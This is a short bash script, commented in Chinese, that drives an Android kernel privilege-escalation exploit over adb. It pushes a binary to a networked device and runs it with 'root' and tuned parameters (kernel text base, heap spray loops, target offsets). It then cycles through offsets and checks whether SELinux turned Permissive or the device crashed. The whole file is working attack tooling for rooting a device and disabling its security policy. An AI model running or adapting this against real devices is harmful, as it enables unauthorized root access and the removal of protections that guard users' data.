#!/bin/bash
# 写完驻留 → 立刻读 getenforce（不自杀进程）
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/tmp/glf.m6}
COMMON="G12_TEXT_BASE=0xffffff8008080000 G12_STAMP_FX1=1 G12_FX1_VERIFY=1 G12_FX1_LK_OFF=0x50 G12_SPRAY_LOOP=3 G12_TRIG_N=1 G12_PARK_SPIN=1 G12_TASK_FROM_CUR=1 G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0 G12_SKIP_TRIGGER=1 G12_SKIP_SLIDE=1 G12_MARK_SD=1 G12_PARK_AFTER_WRITE=1"
wait_up(){ for i in $(seq 1 110); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 7; done; return 1; }
for off in ${OFFS:-0x2485200 0x2465200 0x3449BC0}; do
  U0=$(wait_up) || { echo "[$off] no device"; continue; }
  timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  # 后台起 exploit（因为它会驻留），不阻塞
  timeout 60 $ADB shell "cd /data/local/tmp && $COMMON G12_FX1_TARGET_REL=$off ./glfZ root >/dev/null 2>&1 &" 2>/dev/null
  E=""; G=""
  for k in $(seq 1 12); do
    sleep 4
    G=$(timeout 8 $ADB shell 'getenforce' 2>/dev/null|tr -d '\r')
    E=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
    [ -n "$G" ] && break
  done
  M=$(timeout 12 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
  V="CRASH"; [ -n "$E" ] && [ "$E" -gt "$U0" ] 2>/dev/null && V="ALIVE"
  echo "[$off] U0=$U0 U=$E => $V  getenforce='$G'"
  echo "    marks=${M:0:130}"
  case "$G" in Permissive*) echo "[$off] *** PERMISSIVE ***"; break;; esac
  adb shell 'pkill -f glfZ' >/dev/null 2>&1; sleep 5
done
